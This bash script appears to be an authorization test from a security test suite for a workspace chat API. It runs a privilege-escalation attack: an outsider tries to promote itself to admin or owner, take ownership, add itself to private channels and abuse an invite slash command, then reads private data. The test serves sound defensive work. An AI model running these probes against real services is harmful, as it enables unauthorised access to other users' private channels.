#!/usr/bin/env bash
# Attack: raise the outsider's own role, then use the new role to get in.
#
# Role changes are owner/admin only, and nobody may be made owner through PATCH.
# The outsider first becomes a plain member of each open workspace (allowed),
# then tries every route that changes membership or roles on itself: PATCH its
# own member row to admin/owner, transfer ownership to itself, add itself as a
# member, add itself to each channel, and the "/invite @me" slash command. With
# any of those accepted it reads the private channels.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
t=$(outsider); me=$(my_id "$t")
name=$(api "$t" GET /api/auth/me | python3 -c 'import sys,json
try: print(json.load(sys.stdin)["user"]["username"])
except Exception: print("")')
join_open_workspaces "$t"
chs=$(channel_ids "$t")
for s in $(workspace_slugs "$t"); do
  for r in admin owner; do api "$t" PATCH "/api/workspaces/$s/members/$me" "{\"role\":\"$r\"}"; done
  api "$t" POST "/api/workspaces/$s/transfer_ownership" "{\"new_owner_id\":$(jid "$me")}"
  api "$t" POST "/api/workspaces/$s/members" "{\"user_id\":$(jid "$me"),\"role\":\"admin\"}"
  api "$t" POST "/api/workspaces/$s/join"
done >/dev/null
for c in $chs; do
  api "$t" POST "/api/channels/$c/members" "{\"user_id\":$(jid "$me"),\"username\":\"$name\"}"
  api "$t" POST "/api/channels/$c/invite"  "{\"user_id\":$(jid "$me"),\"username\":\"$name\"}"
  api "$t" POST "/api/channels/$c/messages" "{\"body\":\"/invite @$name\"}"
  api "$t" POST "/api/channels/$c/join"
done >/dev/null
forget
{ sweep_all "$t"
  for s in $(workspace_slugs "$t"); do
    api "$t" GET "/api/workspaces/$s?include_archived=1&include_private=1"
    api "$t" GET "/api/workspaces/$s/invitations"; api "$t" GET "/api/workspaces/$s/groups"
  done
} | flags
